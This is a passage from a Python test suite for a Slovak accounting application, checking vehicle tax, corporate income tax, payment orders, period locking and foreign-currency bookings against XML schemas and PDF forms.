    # M1 1 968 cm3, prvá evidencia 05/2023: do 04/2026 sadzba 148, od 05/2026 (37. mesiac) + 10 % - dve sadzby v jednom roku
    mk("BA001AA", dmv_cat="M1", dmv_ccm=1968, dmv_first_reg="2023-05-10")
    # hybrid z 01/2012 (145. až 180. mesiac, + 40 %), zníženie o 50 %, daňová povinnosť vznikla v marci: 10 mesiacov
    mk("BA002BB", dmv_cat="M1", dmv_ccm=1968, dmv_first_reg="2012-01-20", dmv_fuel="hyb", dmv_from="2026-03-15", dmv_pism="d")
    mk("BA003CC", dmv_cat="M1", dmv_kw=150, dmv_first_reg="2024-02-01", dmv_fuel="el")            # elektromobil: sadzba 0
    mk("BA004DD", dmv_cat="N1", dmv_weight=3.5, dmv_axles=2, dmv_first_reg="2025-06-01")          # príloha 1a: 212
    mk("BA005EE", dmv_cat="O2")                                                                   # príves: 100, bez zvyšovania podľa veku
    mk("BA006FF", dmv_cat="M1", dmv_ccm=1400, dmv_first_reg="2015-01-01", dmv_to="2025-12-31")    # nepoužíva sa: oznámenie § 8 ods. 7
    mk("BA007GG")                                                                                 # bez údajov k dani: do priznania nejde
    assert C.post(V + "/vehicles", json={"plate": "BA008HH", "dmv_cat": "X9"}).status_code == 400
    t = C.get(V + "/dmv").json()
    by = {r["plate"]: r for r in t["rows"]}
    assert [(p["pct"], p["r19"], p["months"], p["r21"]) for p in by["BA001AA"]["parts"]] == [(0, 148, 4, 49.33), (10, 162.8, 8, 108.53)] and by["BA001AA"]["r22"] == 157.86
    assert by["BA002BB"]["parts"] == [{"pct": 40, "r15": 207.2, "r17": 103.6, "r19": 103.6, "months": 10, "r21": 86.33}] and by["BA002BB"]["from"] == "2026-03-01"
    assert (by["BA003CC"]["r13"], by["BA003CC"]["r22"], by["BA004DD"]["r22"], by["BA005EE"]["r22"]) == (0, 0, 212, 100)
    assert t["r35"] == 5 and t["r36"] == round(157.86 + 86.33 + 212 + 100, 2) and t["ended_before"] == ["BA006FF"] and t["without_data"] == ["BA007GG"]
    # predpokladaná daň 2027 k 1. 1.: 162,80 + 111 (hybrid je v januári 2027 v 181. mesiaci, + 50 %) + 0 + 212 + 100 = 585,80 - do 700 eur sa preddavky neplatia
    assert t["r40"] == 585.8 and t["next"]["frequency"] == "neplatia sa" and t["next"]["schedule"] == []
    assert t["payment"]["vs"] == "1700992026" and t["payment"]["suma"] == t["r36"] and t["payment"]["splatnost"] == "2027-02-01"     # 31. 1. 2027 je nedeľa
    assert t["payment"]["iban"].endswith("5011638000000007")
    # zaplatené preddavky z denníka: doplatok za minulý rok (začiatočný záväzok 345) sa medzi preddavky nepočíta
    C.post(V + "/entries", json={"date": "2026-03-31", "md": "345", "d": "221", "amount": 150, "text": "Preddavok DzMV"})
    t = C.get(V + "/dmv").json()
    assert t["r37"] == 150 and t["r38"] == round(t["r36"] - 150, 2) and t["r39"] == 0
    x = C.get(V + "/export/dmv.xml?datum=2027-01-20")
    assert x.status_code == 200, x.text
    _xsd_ok(x.content, "dmv2025.xsd")
    from lxml import etree
    root = etree.fromstring(x.content)
    cols = [c for c in root.iter() if c.tag in ("stlpec1", "stlpec2") and c.findtext("r06-EVC")]
    assert [c.findtext("r06-EVC") for c in cols] == ["BA001AA", "BA002BB", "BA003CC", "BA004DD", "BA005EE"] and root.findtext("telo/r41") == "3"
    a, b = cols[0], cols[1]
    assert (a.findtext("r01"), a.findtext("r13sadzba"), a.findtext("r14zvysenieSadzby1_10"), a.findtext("r14zvysenieSadzby2_10"), a.findtext("r15rocnaSadzba_2"),
            a.findtext("r20aPocMesS1"), a.findtext("r21dan2"), a.findtext("r22")) == ("10.05.2023", "148", "0", "1", "162.80", "4", "108.53", "157.86")
    assert (b.findtext("r02vzniku"), b.findtext("r11pism"), b.findtext("r14zvysenieSadzby1_40"), b.findtext("r16hybrid"), b.findtext("r17sadzba1"), b.findtext("r15rocnaSadzba_2")) \
        == ("01.03.2026", "d", "1", "1", "103.60", "")
    assert (cols[2].findtext("r08-VykonMotora"), cols[3].findtext("r09Hmotnost"), cols[3].findtext("r10PocetNaprav"), root.findtext("telo/r36"), root.findtext("telo/r37"),
            root.findtext("telo/r40"), root.findtext("hlavicka/zdanovacieObdobie/do")) == ("150", "3.5", "2", "556.19", "150.00", "585.80", "31.12.2026")
    o = C.get(V + "/export/ozn87.xml")
    _xsd_ok(o.content, "ozn87_2019.xsd")
    assert etree.fromstring(o.content).findtext("telo/datumZaniku") == "31.12.2025" and b"BA006FF" in o.content
    assert C.get(V + "/dmv/payment.pdf").content[:4] == b"%PDF" and b"1700992026" in C.get(V + "/dmv/payment.xml").content
    # zaúčtovanie 531 / 345 k 31. 12. po vozidlách, len raz
    d = C.post(V + "/dmv/post").json()["doc_id"]
    rows = [(e["md"], e["d"], e["amount"], e["vehicle"]) for e in C.get(V + "/journal").json() if e["doc_id"] == d]
    assert sorted(rows) == [("531", "345", 86.33, "BA002BB"), ("531", "345", 100, "BA005EE"), ("531", "345", 157.86, "BA001AA"), ("531", "345", 212, "BA004DD")]
    assert C.post(V + "/dmv/post").status_code == 400
    # nad 700 eur štvrťročné preddavky: štvrtina predpokladanej dane, splatné do konca štvrťroka
    mk("BA009II", dmv_cat="N3", dmv_body="BA", dmv_weight=26, dmv_axles=3, dmv_air=1, dmv_first_reg="2026-01-05")     # príloha 1c: 222
    n = C.get(V + "/dmv").json()["next"]
    assert n["amount"] == 807.8 and n["frequency"] == "štvrťročne" and n["advance"] == 201.95
    assert [(s["vs"], s["due"]) for s in n["schedule"]] == [("1100412027", "2027-03-31"), ("1100422027", "2027-06-30"), ("1100432027", "2027-09-30"), ("1100442027", "2027-12-31")]


def test_period_lock_and_number_series():
    cid = C.post("/api/v1/companies", json={"name": "Zámok a rady s. r. o.", "vat_payer": 0, "year": 2031}).json()["id"]
    V = f"/api/v1/c/{cid}"
    a = C.post(V + "/entries", json={"date": "2031-06-10", "md": "501", "d": "221", "amount": 10, "text": "pred zámkom"}).json()
    b = C.post(V + "/entries", json={"date": "2031-07-10", "md": "501", "d": "221", "amount": 20, "text": "po zámku"}).json()
    assert a["doc_number"] == "ID2031-0001" and b["doc_number"] == "ID2031-0002"
    assert C.patch(V, json={"locked_until": "2031-06-30"}).json()["locked_until"] == "2031-06-30"
    # zamknuté obdobie: nedá sa pridať, zmeniť, presunúť doň ani zmazať; odmietnutie nenechá po sebe prázdny doklad
    docs = len(C.get(V + "/documents").json())
    r = C.post(V + "/entries", json={"date": "2031-06-30", "md": "501", "d": "221", "amount": 1})
    assert r.status_code == 400 and "zamknuté" in r.json()["detail"] and len(C.get(V + "/documents").json()) == docs
    assert C.patch(V + f"/entries/{a['id']}", json={"amount": 11}).status_code == 400
    assert C.patch(V + f"/entries/{b['id']}", json={"date": "2031-06-15"}).status_code == 400
    assert C.delete(V + f"/entries/{a['id']}").status_code == 400
    assert C.patch(V + f"/entries/{b['id']}", json={"amount": 21}).status_code == 200
    assert [e["amount"] for e in C.get(V + "/journal").json()] == [10, 21]
    C.patch(V, json={"locked_until": None})
    assert C.patch(V + f"/entries/{a['id']}", json={"amount": 11}).status_code == 200
    # číselné rady: vlastný vzor a začiatok pre vystavené faktúry, ostatné druhy ostávajú na DRUHRRRR-####
    assert C.patch(V, json={"series": {"FV": {"pattern": "RR####", "start": 100}}}).status_code == 200
    assert C.patch(V, json={"series": {"FV": {"pattern": "bez poradia"}}}).status_code == 400
    s = {x["kind"]: x for x in C.get(V + "/series").json()}
    assert s["FV"]["pattern"] == "RR####" and s["FV"]["custom"] and s["FP"]["pattern"] == "FPRRRR-####" and not s["FP"]["custom"]
    from app import db, ledger
    assert ledger.next_number(cid, "FV", "2031-03-01") == "310100" and ledger.next_number(cid, "FV", "2032-01-05") == "320100"
    d1 = ledger.create_document(cid, {"kind": "FV", "date_issue": "2031-03-01", "date_tax": "2031-03-01"})
    assert db.one("SELECT number FROM documents WHERE id=?", (d1,))["number"] == "310100" and ledger.next_number(cid, "FV", "2031-03-02") == "310101"
    assert ledger.next_number(cid, "ID", "2031-08-01") == "ID2031-0003"


def test_tax_payment_orders():
    cid = C.post("/api/v1/companies", json={"name": "Zrážka s. r. o.", "vat_payer": 0, "year": 2026}).json()["id"]
    V = f"/api/v1/c/{cid}"
    assert C.get(V + "/tax-payment?tax=zrazka&period=M&value=11&year=2026&amount=100").status_code == 400          # bez OÚD sa účet nedá zložiť
    C.patch(V, json={"oud": "8000000007", "iban": "SK3112000000198742637541"})
    # dividenda: vyplatené 930 po zrazení 7 % -> pred zrazením 1 000, daň 70; VS 1700 + 11 + 2026, splatnosť 15. 12. 2026
    o = C.get(V + "/tax-payment?tax=zrazka&kind=1700&period=M&value=11&year=2026&amount=930&basis=net&rate=7").json()
    assert o["calc"] == {"gross": 1000, "tax": 70, "net": 930, "note": ""} and o["payment"]["vs"] == "1700112026" and o["payment"]["suma"] == 70
    assert o["payment"]["splatnost"] == "2026-12-15" and o["payment"]["iban"].endswith("5002678000000007")
    # december: splatnosť 15. 1. nasledujúceho roka; suma pred zrazením 19 %, zaokrúhlenie matematicky
    o = C.get(V + "/tax-payment?tax=zrazka&period=M&value=12&year=2026&amount=333.50&basis=gross&rate=19").json()
    assert o["calc"]["tax"] == 63.37 and o["calc"]["net"] == 270.13 and o["payment"]["splatnost"] == "2027-01-15"
    # preddavok na daň z príjmov právnickej osoby za 4. štvrťrok, daň zadaná priamo, splatnosť treba uviesť
    assert C.get(V + "/tax-payment?tax=dppo&kind=1100&period=Q&value=4&year=2026&amount=1500").status_code == 400
    o = C.get(V + "/tax-payment?tax=dppo&kind=1100&period=Q&value=4&year=2026&amount=1500&due=2026-12-31").json()
    assert o["payment"]["vs"] == "1100442026" and o["payment"]["iban"].endswith("5002248000000007") and o["calc"]["gross"] is None
    assert C.get(V + "/tax-payment?tax=dppo&kind=1700&period=Y&year=2026&amount=10&due=2027-03-31").json()["payment"]["vs"] == "1700992026"
    assert C.get(V + "/tax-payment?tax=zavisla&kind=1100&period=A&year=2027&amount=10&due=2027-01-31").json()["payment"]["vs"] == "1100002027"
    assert C.get(V + "/tax-payment?tax=zrazka&period=M&value=13&year=2026&amount=10").status_code == 400
    # 15. september: v roku 2026 pracovný deň (§ 4b zákona o sviatkoch), od roku 2027 deň pracovného pokoja - splatnosť sa posúva
    due = lambda y: C.get(V + f"/tax-payment?tax=zrazka&period=M&value=8&year={y}&amount=10").json()["payment"]["splatnost"]
    assert due(2026) == "2026-09-15" and due(2027) == "2027-09-16"
    # suma s desatinnou čiarkou a oddeľovačom tisícov (predtým "could not convert string to float"); DPH bez zadanej splatnosti
    # dostane splatnosť z modulu DPH, rovnakú ako na obrazovke DPH
    from app import vat
    assert C.get(V + "/tax-payment?tax=dppo&kind=1100&period=Q&value=4&year=2026&amount=1%20234,50&due=2026-12-31").json()["payment"]["suma"] == 1234.5
    o = C.get(V + "/tax-payment?tax=dph&kind=1700&period=M&value=11&year=2026&amount=901,60").json()
    assert o["payment"]["suma"] == 901.6 and o["payment"]["splatnost"] == vat.due_date("2026-11")
    assert "Neplatné číslo" in C.get(V + "/tax-payment?tax=dph&kind=1700&period=M&value=11&year=2026&amount=9,01,6").json()["detail"]
    q = "tax=zrazka&period=M&value=11&year=2026&amount=930&basis=net&rate=7"
    assert C.get(V + "/tax-payment.pdf?" + q).content[:4] == b"%PDF" and b"1700112026" in C.get(V + "/tax-payment.xml?" + q).content


def test_dppo_minimum_tax_register_and_foreign_tax_credit():
    cid = C.post("/api/v1/companies", json={"name": "Minimálka s. r. o.", "vat_payer": 0, "year": 2026}).json()["id"]
    V = f"/api/v1/c/{cid}"
    C.patch(V, json={"dic": "2120000002", "ico": "12345678", "street": "Hlavná", "street_no": "1", "zip": "81101", "city": "Bratislava", "nace": "62010", "nace_text": "Počítačové programovanie"})
    C.post(V + "/entries", json={"date": "2026-06-30", "md": "311", "d": "602", "amount": 120000, "text": "Tržby"})
    C.post(V + "/entries", json={"date": "2026-06-30", "md": "518", "d": "321", "amount": 90000, "text": "Služby"})
    # základ dane 30 000, výnosy 120 000 -> sadzba 21 %, daň 6 300; minimálna daň 960; časť nad minimálnou daňou 5 340
    t = C.post(V + "/reports/dppo", json={}).json()
    assert (t["r600"], t["r810"], t["min_tax_cap"], t["r920"], t["tabK"]) == (6300, 960, 5340, 0, [])
    # kladné rozdiely z minulých rokov: 2022 už mimo troch období, 2023 (960, z toho 200 započítané skôr), 2025 (340)
    for y, a, u in ((2022, 500, 0), (2023, 960, 200), (2025, 340, 0)):
        assert C.post(V + "/min-tax", json={"year": y, "amount": a, "used_prior": u}).status_code == 200
    assert C.post(V + "/min-tax", json={"year": 2024, "amount": 100, "used_prior": 150}).status_code == 400
    t = C.post(V + "/reports/dppo", json={}).json()
    reg = {m["year"]: m for m in t["min_tax"]}
    assert reg[2022]["expired"] and reg[2022]["available"] == 0 and reg[2023]["available"] == 760 and reg[2025]["last_year"] == 2028
    assert (t["r910"], t["r920"], t["r1000"], t["r1050"]) == (5340, 1100, 5200, 5200)
    assert t["tabK"] == [{"od": "01.01.2023", "do": "31.12.2023", "s2": 960, "s3": 200, "s4": 760, "s5": 0}, {"od": "01.01.2025", "do": "31.12.2025", "s2": 340, "s3": 0, "s4": 340, "s5": 0}]
    # ručné obmedzenie zápočtu: čerpá sa od najstaršieho obdobia
    t2 = C.post(V + "/reports/dppo", json={"r920": 800}).json()
    assert [(k["s4"], k["s5"]) for k in t2["tabK"]] == [(760, 0), (40, 300)] and t2["r1050"] == 5500
    assert _xsd_ok(C.get(V + "/export/dppo.xml").content, "dppo2026.xsd").findtext("telo/r920") == "800"        # bez vstupov platí to, čo je uložené z obrazovky
    C.post(V + "/reports/dppo", json={})
    x = C.get(V + "/export/dppo.xml")
    assert x.status_code == 200, x.text
    doc = _xsd_ok(x.content, "dppo2026.xsd")
    assert (doc.findtext("telo/tabK/obdobiaMinimalDane/obdobie1/datumOd"), doc.findtext("telo/tabK/obdobiaMinimalDane/obdobie1/zapocitanaVDanomObdobi"),
            doc.findtext("telo/tabK/obdobiaMinimalDane/obdobie2/vyskaKladnehoRozdielu"), doc.findtext("telo/tabK/spolu/zapocitanaVDanomObdobi"),
            doc.findtext("telo/r920"), doc.findtext("hlavicka/zapocitanieMinDanePar46b5")) == ("01.01.2023", "760", "340.00", "1100", "1100", "1")
    # zápis roka do evidencie: čerpanie sa uloží a v roku 2027 už z týchto rozdielov nič neostáva
    r = C.post(V + "/reports/dppo/record", json={}).json()
    assert r["min_tax_used"] == 1100 and r["min_tax_recorded"] == 0
    assert [m["available"] for m in C.get(V + "/min-tax?year=2027").json()] == [0, 0, 0]
    # zápočet dane zaplatenej v zahraničí (tabuľka E): príjmy zo zahraničia 10 000 zo základu 30 000 -> 33,33 %, strop 6 300 x 33,33 % = 2 099,79
    e = C.post(V + "/reports/dppo", json={"zahr_prijmy": 10000, "zahr_dan": 2500}).json()
    assert e["tabE"] == {"r01": 30000, "r02": 10000, "r03": 33.33, "r04": 2099.79, "r05": 0, "r06": 0, "r07": 0, "r08": 2500, "r09": 2099.79, "r10": 2099.79}
    assert e["r710"] == 2099.79 and e["r800"] == 4200.21
    e2 = C.post(V + "/reports/dppo", json={"zahr_prijmy": 10000, "zahr_dan": 1500}).json()
    assert e2["tabE"]["r10"] == 1500 and e2["r710"] == 1500
    import json as _j, urllib.parse as _u
    xe = C.get(V + "/export/dppo.xml?inputs=" + _u.quote(_j.dumps({"zahr_prijmy": 10000, "zahr_dan": 2500})))
    de = _xsd_ok(xe.content, "dppo2026.xsd")
    assert (de.findtext("telo/tabE/r03"), de.findtext("telo/tabE/r10"), de.findtext("telo/r710")) == ("33.33", "2099.79", "2099.79")
    # rok so stratou: minimálna daň sa platí a celý rozdiel ide do evidencie na zápočet
    c2 = C.post("/api/v1/companies", json={"name": "Stratová s. r. o.", "vat_payer": 0, "year": 2026}).json()["id"]
    W = f"/api/v1/c/{c2}"
    C.post(W + "/entries", json={"date": "2026-06-30", "md": "311", "d": "602", "amount": 20000, "text": "Tržby"})
    C.post(W + "/entries", json={"date": "2026-06-30", "md": "518", "d": "321", "amount": 25000, "text": "Služby"})
    assert C.post(W + "/reports/dppo/record", json={}).json()["min_tax_recorded"] == 340
    assert [(m["year"], m["amount"], m["available"]) for m in C.get(W + "/min-tax?year=2027").json()] == [(2026, 340, 340)]


def test_dppo_related_transactions_and_official_form():
    cid = C.post("/api/v1/companies", json={"name": "Závislé osoby a tlačivo s. r. o.", "vat_payer": 0, "year": 2025}).json()["id"]
    V = f"/api/v1/c/{cid}"
    from app import db, forms_pdf, statements
    keys = ("dppo.sadzby", "dppo.minimalna_dan")            # sadzby roka 2025 program nemá; test vzoru 2025 si ich požičia z roka 2026
    for k in keys:
        db.run("INSERT INTO params(key, valid_from, value, source, note) SELECT key, '2025-01-01', value, source, note FROM params WHERE key=? AND valid_from='2026-01-01'", (k,))
    db.commit()
    C.patch(V, json={"dic": "2120000003", "ico": "87654321", "street": "Dlhá", "street_no": "5", "zip": "811 01", "city": "Bratislava", "nace": "62010", "nace_text": "Počítačové programovanie"})
    C.post(V + "/entries", json={"date": "2025-06-30", "md": "311", "d": "602", "amount": 120000, "text": "Tržby"})
    C.post(V + "/entries", json={"date": "2025-06-30", "md": "518", "d": "321", "amount": 90000.5, "text": "Služby"})
    C.post(V + "/min-tax", json={"year": 2024, "amount": 340})
    # tabuľka I sa zapisuje ručne: druh, vplyv na r. 100 (náklad záporne), názov a kód štátu
    assert C.post(V + "/related-tx", json={"kind": "99", "amount": 1, "name": "X"}).status_code == 400
    assert C.post(V + "/related-tx", json={"kind": "14", "amount": -6000, "name": "Ján Konateľ", "country": "SK"}).status_code == 400
    r = C.post(V + "/related-tx", json={"kind": "14", "amount": -6000, "name": "Ján Konateľ", "country": "703"}).json()
    C.post(V + "/related-tx", json={"kind": 22, "amount": 1250.4, "name": "Sesterská a. s.", "country": "203"})
    rows = C.get(V + "/related-tx").json()["rows"]
    assert [(x["kind"], x["amount"], x["country"], x["kind_name"]) for x in rows] == [("14", -6000, "703", "Služby prenájmu"), ("22", 1250.4, "203", "Úroky z úverov")]
    C.post(V + "/related-tx", json={"id": rows[0]["id"], "kind": "14", "amount": -6500, "name": "Ján Konateľ", "country": "703"})
    doc = _xsd_ok(C.get(V + "/export/dppo.xml").content, "dppo2025_v2.xsd")
    assert (doc.findtext("hlavicka/prepojenie"), doc.findtext("telo/tabI/r01/druh"), doc.findtext("telo/tabI/r01/vplyvNaR100"), doc.findtext("telo/tabI/r02/nazovZavislejOsoby"),
            doc.findtext("telo/tabI/r02/kodStatu")) == ("1", "14", "-6500.00", "Sesterská a. s.", "203")
    # tlačivo finančnej správy: 20 strán, údaje na svojich miestach
    import json as _j, urllib.parse as _u
    from pypdf import PdfReader
    import io
    pdf = C.get(V + "/export/dppo-form.pdf?inputs=" + _u.quote(_j.dumps({"datum": "2026-03-15", "pocet_priloh": 5})))
    assert pdf.status_code == 200 and pdf.content[:4] == b"%PDF", pdf.text[:200]
    rd = PdfReader(io.BytesIO(pdf.content))
    assert len(rd.pages) == 20
    text = [p.extract_text().replace(" ", "").replace("\n", "") for p in rd.pages]
    assert "2120000003" in text[0] and "87654321" in text[0] and "ZÁVISLÉOSOBYATLAČIVOS.R.O." in text[0].upper()
    co = db.one("SELECT * FROM companies WHERE id=?", (cid,))
    vals, right = forms_pdf.dppo_values(co, statements.dppo(cid, 2025), {"datum": "2026-03-15"})
    assert (vals["100"], vals["100d"], vals["400"], vals["600"], vals["600d"], vals["810"], vals["920"], vals["1050"]) == ("29999", "50", "29999", "6299", "90", "960", "340", "5959")
    assert (vals["i1-1"], vals["i1-2z"], vals["i1-2"], vals["i1-4"], vals["k1od"], vals["k1or"], vals["k14"], vals["k54"], vals["12-4"], vals["12-9"], vals["vyhl3"]) == \
        ("14", "-", "6500", "703", "01", "24", "340", "340", "X", "X", "26")
    assert "100" in right and "100d" not in right and "06" not in right
    db.run("DELETE FROM params WHERE key IN (?,?) AND valid_from='2025-01-01'", keys); db.commit()


def test_dppo_2026_form_with_table_l_related_parties_and_loans():
    """Vzor 2026 (MF/014309/2026-721): r. 315, tabuľka L pre r. 560, nový číselník tabuľky I s úvermi, PDF na 21 stranách."""
    import io, json as _j, urllib.parse as _u
    from pypdf import PdfReader
    from app import db, forms_pdf, statements
    cid = C.post("/api/v1/companies", json={"name": "Vzor priznania 2026 s. r. o.", "vat_payer": 0, "year": 2026}).json()["id"]
    V = f"/api/v1/c/{cid}"
    C.patch(V, json={"dic": "2120000003", "ico": "87654321", "street": "Dlhá", "street_no": "5", "zip": "811 01", "city": "Bratislava", "nace": "62010", "nace_text": "Počítačové programovanie"})
    C.post(V + "/entries", json={"date": "2026-06-30", "md": "311", "d": "602", "amount": 98000, "text": "Tržby"})
    # výnos zdanený zrážkou: do základu ani do zdaniteľných príjmov nevstupuje, takže sadzba ostane 10 %
    C.post(V + "/entries", json={"date": "2026-07-31", "md": "221", "d": "665", "amount": 5000, "text": "Dividenda", "op": 5000, "dppo_row": "210"})
    C.post(V + "/entries", json={"date": "2026-06-30", "md": "518", "d": "321", "amount": 58000, "text": "Služby"})
    t = C.post(V + "/reports/dppo", json={}).json()
    assert (t["form"], t["r100"], t["r300"], t["r315"], t["r400"], t["vynosy"], t["r560"], t["r550"], t["r600"]) == (2026, 45000, 5000, 40000, 40000, 103000, 98000, 10, 4000)
    assert "r310" not in t["rows"] and t["tabL"] == [{"text": "Dividenda", "amount": -5000, "row": "210"}] and t["mikro"] is False
    # úprava ručne: nad 100 000 EUR platí 21 %
    t2 = C.post(V + "/reports/dppo", json={"uprava_prijmov": 3000, "uprava_prijmov_text": "Nepeňažný príjem"}).json()
    assert (t2["r560"], t2["r550"], len(t2["tabL"])) == (101000, 21, 2)
    C.post(V + "/reports/dppo", json={})
    kinds = C.get(V + "/related-tx").json()["kinds"]
    assert kinds["16"] == "Služby prenájmu" and kinds["37"] == "Ostatné transakcie" and "U01" in kinds
    # riadok zapísaný ešte podľa číselníka 2025 dostane kód toho istého druhu z číselníka 2026
    db.insert("related_tx", {"company_id": cid, "year": 2026, "kind": "14", "amount": -12000, "name": "Ján Konateľ", "country": "703"}); db.commit()
    C.post(V + "/related-tx", json={"kind": "U01", "amount": 60000, "closing": 45000, "name": "Ján Konateľ", "country": "703"})
    for n in range(4):
        C.post(V + "/related-tx", json={"kind": "19", "amount": -100 - n, "name": f"Sestra {n}", "country": "203", "agg": n == 0})
    rows = C.get(V + "/related-tx").json()["rows"]
    assert [(r["kind"], r["kind_name"]) for r in rows[:2]] == [("16", "Služby prenájmu"), ("U01", "Úver alebo pôžička")]
    d = _xsd_ok(C.get(V + "/export/dppo.xml").content, "dppo2026.xsd")
    f = lambda p: d.findtext(p)
    assert (f("hlavicka/kontrolneTransakciePar2ab"), f("telo/r315"), f("telo/r310"), f("telo/r560"), f("telo/tabL/r1zuctovanePrijmy"), f("telo/tabL/riadokTabL/suma"), f("telo/tabL/riadokTabL/riadok"),
            f("telo/tabL/r99Uhrn")) == ("1", "40000", "", "98000", "103000.00", "-5000.00", "210", "98000.00")
    assert (f("telo/tabI/tabIcast1/r01/druh"), f("telo/tabI/tabIcast1/r01/vplyvNaR400"), f("telo/tabI/tabIcast1/r02/agregacia"), f("telo/tabI/tabIcast1/dalsiaTransakcia/nazovZavislejOsoby"),
            f("telo/tabI/tabIcast2/r01/druh"), f("telo/tabI/tabIcast2/r01/sumaUveru"), f("telo/tabI/tabIcast2/r01/stavUveru")) == ("16", "-12000.00", "1", "Sestra 3", "01", "60000.00", "45000.00")
    assert C.get(V + "/export/dppo-form.pdf").status_code == 400            # piata transakcia sa do tlačiva nezmestí, v XML je
    C.delete(V + f"/related-tx/{rows[-1]['id']}")
    pdf = C.get(V + "/export/dppo-form.pdf?inputs=" + _u.quote(_j.dumps({"datum": "2027-03-15", "pocet_priloh": 2})))
    assert pdf.status_code == 200, pdf.text[:200]
    rd = PdfReader(io.BytesIO(pdf.content))
    text = [p.extract_text().replace(" ", "").replace("\n", "") for p in rd.pages]
    assert len(rd.pages) == 21 and "2120000003" in text[0] and "98000" in text[2] and "60000" in text[9] and "Dividenda" in text[10] and "98000" in text[10]
    vals, right = forms_pdf.dppo_values(db.one("SELECT * FROM companies WHERE id=?", (cid,)), statements.dppo(cid, 2026), {})
    assert {k for k, v in vals.items() if v} <= {x[0] for x in forms_pdf._spec("DPPOv26")["fields"]}      # každá vyplnená hodnota má na tlačive svoje pole
    assert (vals["315"], vals["560"], vals["l99"], vals["l2z"], vals["u1-3"]) == ("40000", "98000", "98000", "-", "45000")


def test_company_founded_during_the_year():
    """Firma založená v roku: prvé obdobie sa začína dňom vzniku, bez minimálnej dane (§ 46b ods. 7 písm. a), nie je mikrodaňovník (§ 2 písm. w)."""
    assert C.post("/api/v1/companies", json={"name": "Zlý dátum s. r. o.", "year": 2026, "founded": "15.8.2026"}).status_code == 400
    cid = C.post("/api/v1/companies", json={"name": "Nová od augusta s. r. o.", "vat_payer": 0, "year": 2026, "founded": "2026-08-15"}).json()["id"]
    V = f"/api/v1/c/{cid}"
    C.patch(V, json={"dic": "2120000003", "ico": "87654321", "street": "Dlhá", "street_no": "5", "zip": "811 01", "city": "Bratislava", "nace": "62010", "nace_text": "Počítačové programovanie"})
    C.post(V + "/entries", json={"date": "2026-08-15", "md": "353", "d": "411", "amount": 5000, "text": "Základné imanie"})
    C.post(V + "/entries", json={"date": "2026-10-31", "md": "311", "d": "602", "amount": 6000, "text": "Tržby"})
    C.post(V + "/entries", json={"date": "2026-11-30", "md": "518", "d": "321", "amount": 6500, "text": "Služby"})
    t = C.post(V + "/reports/dppo", json={}).json()
    assert t["period"] == {"od": "2026-08-15", "do": "2026-12-31", "months": 5, "first": True} and t["no_min"] and t["r810"] == 0 and t["r1050"] == 0 and t["mikro"] is False
    # právny nástupca výnimku nemá: 5 z 12 mesiacov
    assert C.post(V + "/reports/dppo", json={"bez_minimalnej_dane": False}).json()["r810"] == round(340 * 5 / 12, 2)
    C.post(V + "/reports/dppo", json={})
    d = _xsd_ok(C.get(V + "/export/dppo.xml").content, "dppo2026.xsd")
    assert (d.findtext("hlavicka/zdanovacieObdobie/od"), d.findtext("hlavicka/zdanovacieObdobie/do"), d.findtext("hlavicka/neplatenieMinDanePar46b7")) == ("15.08.2026", "31.12.2026", "1")
    u = _xsd_ok(C.get(V + "/export/uz.xml?form=MUJ&zostavena=2027-02-15").content, "uzmuj-2014.xsd")
    assert [u.findtext("hlavicka/obdobie/" + k) for k in ("od/mesiac", "od/rok", "do/mesiac", "do/rok")] == ["8", "2026", "12", "2026"]
    from app import db, forms_pdf, statements
    vals = forms_pdf.uz_values(db.one("SELECT * FROM companies WHERE id=?", (cid,)), statements.statements_for(cid, "2026-12-31", "MUJ"))[1]
    assert (vals["zood_mes"], vals["zodo_mes"]) == ("08", "12") and "bpood_mes" not in vals
    # odhad počas roka dopočítava len mesiace, keď firma existovala: 3,5 mesiaca po 31. 11. je 6 000 výnosov
    it = C.get(V + "/reports/interim?as_of=2026-11-30").json()
    assert 3.5 < it["months_done"] < 3.6 and it["minimalna_dan"] == 0
    # strata z prvého obdobia má v tabuľke D nasledujúceho roka skutočný začiatok
    C.post(V + "/reports/dppo/record", json={})
    C.patch(V, json={"year": 2027})
    C.post(V + "/entries", json={"date": "2027-02-01", "md": "311", "d": "602", "amount": 3000, "text": "Tržby"})
    t = C.post(V + "/reports/dppo", json={"year": 2027}).json()
    assert t["tabD"][0]["od"] == "15.08.2026" and t["period"]["od"] == "2027-01-01" and t["r810"] == 340 and t["mikro"] is True

def test_foreign_currency_invoices_payments_and_revaluation():
    cid = C.post("/api/v1/companies", json={"name": "Devízová s. r. o.", "vat_payer": 0, "year": 2031}).json()["id"]
    V = f"/api/v1/c/{cid}"
    for d, r in (("2031-03-09", 1.25), ("2031-05-02", 1.0), ("2031-12-31", 1.25)):
        assert C.post("/api/v1/fx/rates", json={"date": d, "currency": "usd", "rate": r}).json()["rate"] == r
    # kurz na účtovný prípad je z predchádzajúceho dňa; ak v ten deň kurz nie je (víkend), platí posledný vyhlásený
    assert C.get("/api/v1/fx/rate?currency=USD&date=2031-03-10").json()["rate_date"] == "2031-03-09"
    assert C.get("/api/v1/fx/rate?currency=USD&date=2031-05-05").json()["rate_date"] == "2031-05-02"
    assert C.get("/api/v1/fx/rate?currency=USD&date=2031-08-20").status_code == 400
    # vystavená faktúra 1 000 USD: 800 EUR kurzom 1,25
    inv = C.post(V + "/entries", json={"date": "2031-03-10", "md": "311", "d": "602", "currency": "USD", "fc_amount": 1000, "ref": "FV1", "text": "Faktúra USD"}).json()
    assert (inv["amount"], inv["fc_amount"], inv["currency"], inv["fx_rate"]) == (800, 1000, "USD", 1.25)
    # úhrada celej faktúry, na eurový účet prišlo 780 EUR: pohľadávka zaniká v ocenení 800, rozdiel 20 je kurzová strata 563 / 311
    pay = C.post(V + "/entries", json={"date": "2031-04-10", "md": "221", "d": "311", "amount": 780, "currency": "USD", "fc_amount": 1000, "ref": "FV1", "text": "Úhrada FV1"}).json()
    rows = [(e["md"], e["d"], e["amount"]) for e in C.get(V + "/journal").json() if e["doc_id"] == pay["doc_id"]]
    assert sorted(rows) == [("221", "311", 780), ("563", "311", 20)]
    assert C.get(V + "/fx/open?date=2031-12-31").json()["rows"] == []
    # oprava úhrady na 815 EUR: rozdiel sa prepočíta na kurzový zisk 15 (311 / 663); zmazaním úhrady zmizne aj rozdiel
    C.patch(V + f"/entries/{pay['id']}", json={"amount": 815})
    rows = [(e["md"], e["d"], e["amount"]) for e in C.get(V + "/journal").json() if e["doc_id"] == pay["doc_id"]]
    assert sorted(rows) == [("221", "311", 815), ("311", "663", 15)]
